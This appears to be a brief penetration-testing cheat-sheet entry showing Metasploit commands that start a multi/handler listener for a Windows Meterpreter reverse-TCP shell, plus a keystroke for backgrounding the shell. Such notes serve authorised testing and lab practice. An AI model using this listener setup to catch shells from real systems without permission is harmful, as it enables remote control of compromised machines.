
Setting up a listener
```
msfconsole
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST <YOUR_IP>
set LPORT 4444
exploit
```


Backgrounding a meterpreter shell
- Ctrl + z


